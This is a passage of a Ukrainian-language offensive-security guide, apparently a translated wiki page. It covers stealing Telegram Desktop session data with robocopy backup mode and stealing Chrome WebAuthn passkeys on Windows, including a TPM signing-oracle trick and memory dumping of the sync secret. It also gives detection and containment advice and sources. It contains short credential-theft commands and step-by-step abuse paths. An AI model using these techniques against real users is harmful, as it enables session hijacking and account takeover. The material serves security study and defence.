Якщо звичайне читання не вдається, а маркер процесу **вже містить і має ввімкнений** `SeBackupPrivilege`, доступ із підтримкою резервного копіювання є запасним варіантом; він не надає привілей і не підвищує рівень прав процесу. `CreateFileW` із `FILE_FLAG_BACKUP_SEMANTICS` може запитувати семантику резервного копіювання/відновлення та обходити перевірки безпеки файлів за наявності необхідних привілеїв маркера, але сам прапорець не долає несумісне блокування спільного доступу.<sup>[[10]](#references)[[11]](#references)</sup>

Для файлів, заблокованих під час роботи, створіть/прочитайте **тіньову копію тому**; для файлів, доступ до яких обмежено ACL, `robocopy /B` використовує режим резервного копіювання та обходить ACL файлів і каталогів.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Щоб заощадити пропускну здатність, імплант може спершу надіслати лише перелік шляхів до файлів, отримати ідентифікатор знімка разом зі шляхами, які вже зберігаються на C2, і завантажити лише відсутні файли. Отже, невеликі інкрементні передавання після рекурсивного переліку `tdata` усе ще можуть свідчити про успішне викрадення сеансу.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Виявлення та стримування

Встановлюйте кореляцію між рекурсивним доступом до `tdata` з боку процесу, не пов’язаного з Telegram, і ввімкненням `SeBackupPrivilege`, відкриттям файлів із семантикою резервного копіювання, активністю VSS або дочірнім процесом `robocopy.exe` із параметром `/B`. Також шукайте швидкий перебір і `%APPDATA%`, і `%LOCALAPPDATA%\Packages`, за яким ідуть вихідні з’єднання того самого процесу. Після компрометації скористайтеся розділом **Налаштування → Пристрої** (або **Приватність і безпека → Активні сеанси**), щоб завершити невідомі сеанси; саме лише ввімкнення двоетапної перевірки не відкликає вже викрадену авторизацію.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Викрадення ключів доступу / облікових даних WebAuthn із Chrome у Windows

Якщо на хості Windows отримано виконання коду від імені **користувача-жертви** , який використовує **Chrome + синхронізовані ключі доступу в Google Менеджері паролів**, ключі доступу стають цікавою ціллю після експлуатації — навіть **без прав адміністратора/SYSTEM**.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>Цікаві локальні артефакти

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** містить записи **`WebauthnCredentialSpecifics`** , закодовані у форматі protobuf. Процес того самого користувача може перелічити **ідентифікатор RP**, **ім’я користувача**, **ідентифікатор облікових даних** і зашифрований матеріал приватного ключа для синхронізованих ключів доступу.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** зберігає дані про реєстрацію локального пристрою, зокрема **`wrapped_identity_private_key`** і загорнутий секрет, потрібний для відновлення синхронізованих облікових даних.<sup>[[4]](#references)</sup>

Швидка перевірка:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>Прив’язані до TPM блоки ключів усе ще можна зловживати як локальним оракулом підпису

Якщо браузер експортує ключ ідентифікації, захищений TPM, у форматі **`NCRYPT_OPAQUE_KEY_BLOB`** і зберігає цей блок у стані, доступному користувачеві, шкідливому ПЗ **не** потрібно діставати вихідний приватний ключ. Достатньо повторно імпортувати блок на **тому самому комп’ютері** й попросити локальний TPM підписати дані, контрольовані зловмисником:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Це означає, що **прив’язка до обладнання запобігає експорту за межі пристрою, але не використанню від імені того самого користувача на скомпрометованому пристрої**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Практичні способи зловживання

1. **Ретрансляція ключа доступу / ідентифікатора пристрою**<sup>[[4]](#references)</sup>
   - Перелічіть `WebauthnCredentialSpecifics` у LevelDB Chrome.
   - Розпочніть вхід за допомогою ключа доступу й отримайте новий виклик WebAuthn.
   - Використайте викрадений блок `wrapped_identity_private_key` на TPM жертви, щоб підписати прив’язку запиту хмарного автентифікатора.
   - Передайте отримане твердження стороні, що покладається на автентифікацію.
   - Це особливо цінно, коли RP приймає `userVerification=preferred` або не відхиляє твердження з **`UV=0`**.
2. **Перехоплення ключа UV в очікуванні**<sup>[[4]](#references)</sup>
   - Примусово запустіть повторне налаштування, видаливши `passkey_enclave_state` або надіславши коректну підписану операцію `device/forget`.
   - Якщо після налаштування пристрій переходить у стан **`uv_key_pending`**, зареєструйте відкритий ключ UV, контрольований зловмисником.
   - Якщо постачальник не перевіряє атестацію / походження нового ключа UV із захищеного апаратного забезпечення, подальші підписи ключем зловмисника вважаються **`UV=1`**.
3. **Викрадення головного секрету / секрету SDS під час відновлення**<sup>[[4]](#references)</sup>
   - Примусово запустіть відновлення або повторне приєднання, щоб Chrome отримав головний секрет синхронізованих ключів доступу.
   - Стежте за повторним створенням або зміною `passkey_enclave_state`, а потім зніміть дамп пам’яті Chrome, поки в ній міститься відкритий текст **секрету домену безпеки (SDS)** .
   - Використайте відновлений SDS, щоб розшифрувати зашифровані поля в кожному записі `WebauthnCredentialSpecifics` і відновити переносні закриті ключі WebAuthn.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>Ідеї для DFIR / виявлення

- Відстежуйте **видалення/повторне створення** `passkey_enclave_state`.<sup>[[4]](#references)</sup>
- Створюйте сповіщення про аномальний доступ до **`Sync Data\LevelDB`** Chrome з боку процесів, що не є браузером.
- Створюйте сповіщення про **дампи пам’яті Chrome** або підозрілий доступ до пам’яті між процесами.
- Розслідуйте випадки повторного появлення запитів на **PIN-код відновлення Google Password Manager** або неочікуваного повторного налаштування.
- Пам’ятайте, що WebAuthn **`signCount`** часто не допомагає для синхронізованих ключів доступу, оскільки може залишатися незмінним, тож класичне виявлення клонів ненадійне.
## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Unit 42 – Розслідування багаторічних непомічених операцій проти важливих секторів](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: фішинг через макрос Word VBA і SMTP → розшифрування облікових даних hMailServer → Veeam CVE-2023-27532 для отримання SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research — Усередині Ink Dragon: розкриття ретрансляційної мережі та внутрішньої будови прихованої наступальної операції](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Передай ключ доступу: нова поверхня атаки в безпарольній автентифікації](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium — `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / сховище ключів CNG](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Злам Windows: атаки на системи та мережі Microsoft](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Як насправді працює сховище даних Active Directory: що всередині NTDS.dit (частина 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com — віддалене отримання дампу паролів LSASS](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist — Armored Likho розширює свій арсенал кібер шпигунських засобів за допомогою набору інструментів Still](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn — функція CreateFileW і `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn — режим резервного копіювання Robocopy `/B`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Поширені запитання Telegram — завершення активних сеансів](https://telegram.org/faq)
- [14] [Microsoft Learn: Remote Credential Guard і Restricted Admin](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: захист облікових даних і керування ними](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz — підтримувані вхідні дані та короткий посібник](https://github.com/nikaiw/VMkatz)
- [18] [0xdf — HTB: Контрольна точка](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 — QUIC і Covert: нові RAT-програми на базі HTTP/3 націлені на уряди країн Південно-Східної Азії](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
